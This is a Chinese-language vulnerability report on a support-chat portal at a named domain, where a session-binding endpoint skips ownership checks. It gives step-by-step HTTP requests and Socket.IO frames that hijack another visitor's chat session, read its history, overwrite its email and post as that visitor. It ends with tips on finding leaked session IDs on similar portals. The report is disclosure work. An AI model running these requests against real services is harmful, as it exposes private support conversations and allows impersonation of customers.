# NexusOps 门户 chat/support 客服会话 bind-exchange 缺少属主校验 → 任意访客会话接管

## 一句话结论
`POST /api/chat/sessions/{sessionId}/bind-exchange` 只验证调用方 `nexus_portal_token` JWT 有效，
**不要求 visitorToken、不比对会话 visitor_email**；空 body 即可把任意已知 sessionId 绑到调用方客户下，
并静默改写该会话的 `visitor_email`。绑定后即可读全量历史、在访客会话列表看到它、并经 Socket.IO 以
`senderType=VISITOR` 冒充访客发言。

- 入口：`POST https://chat.zke.com/api/chat/sessions/{sessionId}/bind-exchange`
  （`support.zke.com` 同后端同路径同样成立）
- 影响：会话接管（读 + 写），属主校验缺失发生在「绑定」这一步；读接口原本的 401/403 是有效防护。

## 前置条件
1. 一枚有效门户 customer JWT：`nexus_portal_token`，由 `POST /api/public/login`（邮箱验证码）自助取得。
2. 一个目标访客会话 `sessionId`（UUIDv4）。**非 UUID 一律 404**，必须确有真实会话。
3. 无需该会话的 `visitorToken`，无需会话邮箱与账号邮箱一致。
4. 只使用自控会话造数（会话 A 的访客邮箱故意与账号邮箱不同，才能证明邮箱被覆盖）。

## 复现步骤

### 0) 凭证验活
```http
GET /api/public/config HTTP/2
Host: chat.zke.com
Authorization: Bearer <PORTAL_JWT>
```
```json
200 {"auth_customer":{"id":"<customer-uuid>","email":"<账号邮箱>"}}
```
`auth_customer=null` ⇒ 这枚 token 不是门户 JWT（交易所 quick_login 铸出的 token 不被门户认，
`/fe-co-api/get_user_info` 返回 code 0 也没用）。

### 1) 绑定前基线（证明会话确实不属于本账号）
```http
GET /api/chat/sessions/<SID>/messages            # 不带凭证 → 401
GET /api/chat/sessions/<SID>/messages            # 带 B 会话的 visitorToken → 403
GET /api/chat/sessions/<SID>/messages            # 带 A 自己的 visitorToken → 200
```

### 2) 决定性绑定请求（空 body、无 visitorToken）
```http
POST /api/chat/sessions/<SID>/bind-exchange HTTP/2
Host: chat.zke.com
Authorization: Bearer <PORTAL_JWT>
Content-Type: application/json

{}
```
```json
200 {"success":true,"session":{"id":"<SID>","customer_id":"<customer-uuid>",
     "contact_verified":1,"account_source_snapshot":"EXCHANGE_OAUTH",
     "visitor_email":"<账号邮箱>"}}
```
判据要点：返回体里的 `visitor_email` 已从**原访客邮箱**变成**调用方账号邮箱** —— 说明服务端既没校验
会话凭证（没要 visitorToken），也没比对邮箱归属，直接建立了 customer↔session 关联。

等价变体（都实测 200）：
- 用 `Cookie: nexus_portal_token=<PORTAL_JWT>` 代替 Bearer；
- 改打 `support.zke.com` 同路径；
- 对另一个自控会话 B 重复同一请求；
- 同一客户对已绑定会话**重复绑定仍 200**（无「已绑定到其它客户」守卫）。

### 3) 绑定后读取（401/403 → 200）
```http
GET /api/chat/sessions/<SID>/messages HTTP/2
Authorization: Bearer <PORTAL_JWT>
```
200，返回**绑定前**的完整历史消息（content/sender_type 等）。
```http
GET /api/chat/visitor/sessions HTTP/2
Authorization: Bearer <PORTAL_JWT>
```
200，列表中出现该 `id`、`visitor_name`、`last_msg_content`。

> `/api/chat/sessions` 与 `/api/chat/sessions/{id}` 即使带 Bearer 也是 401 —— agent 专用，不是判阴性的依据。

### 4) 以访客身份写入（冒充访客与客服/AI 对话）
```text
wss://chat.zke.com/socket.io/?EIO=4&transport=websocket
40{"customerToken":"<PORTAL_JWT>"}
42["chat:join","<SID>"]
42["chat:message",{"sessionId":"<SID>","content":"canary-<mark>","msg_type":"TEXT","senderType":"VISITOR"}]
```
消息被接受并落库：`sender_type=VISITOR`、`sender_id=<customer-uuid>`，AI 随即回复；
随后 REST 回读可见该条消息。`chat:join` 不需要 visitorToken。

## 判据汇总（缺一不成立）
1. `im/config` 验活 200 且 `auth_customer` 为本账号；
2. 绑定前同会话无凭证 401 / 错 visitorToken 403；
3. `bind-exchange` 仅凭 Bearer + `{}` 返回 200，且 `visitor_email` 被改写为账号邮箱；
4. 绑定后同一 Bearer 读 `/messages` 得 200 并含绑定前消息；
5. `/api/chat/visitor/sessions` 列出该会话；Socket.IO 以 VISITOR 写入成功。

## 边界与证否条件
- `sessionId=0 / abc / 随机 UUID` → 404 `{"error":"会话不存在"}`；
- 无凭证 bind → 401「未检测到有效的交易所登录凭证」；
- 篡改 JWT payload / alg=none → 401「登录凭证已过期」；
- 交易所业务 token（quick_login 铸出、`/fe-co-api/get_user_info` code 0）在门户 `auth_customer=null`、bind 401
  ⇒ 两个身份面不互通；
- 交易所 OAuth 链在 chat 门户已关闭：`POST /api/public/auth/exchange/init` 200 返回 transactionId+state，
  但 `GET start` → 403「Exchange login is not enabled.」；callback-json 伪 code → 400 state mismatch；
  bind-email → 400 授权会话过期。
- **未完成**：为测「已被客户 X 绑定的会话能否被客户 Y 覆盖」需第二枚有效门户 JWT；
  `verify-email/send` 受 Turnstile 保护，headful Chromium 三次均未产出 token，该子结论保持 inferred。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| bind 401「未检测到有效…凭证」 | 用了交易所 token，不是 `nexus_portal_token` |
| bind 401「登录凭证已过期」 | JWT 篡改/过期 |
| bind 404「会话不存在」 | sessionId 不是真实 UUIDv4 |
| 绑定后读仍 401 | 读的是 agent 专用 `/api/chat/sessions/{id}`，应读 `/api/chat/sessions/{id}/messages` |
| Socket.IO 消息不掉 | 未先 `chat:join`，或 auth 用了错误字段名（应为 `customerToken`） |

## 攻击面提示
本缺口的利用门槛是 **sessionId 泄露**（本意未演示泄露渠道）。在同类门户上可从客服工单链接、
会话恢复邮件、前端埋点、Referer、客服转接参数等处找 UUID；验证时只用自控会话，不要绑定真实访客。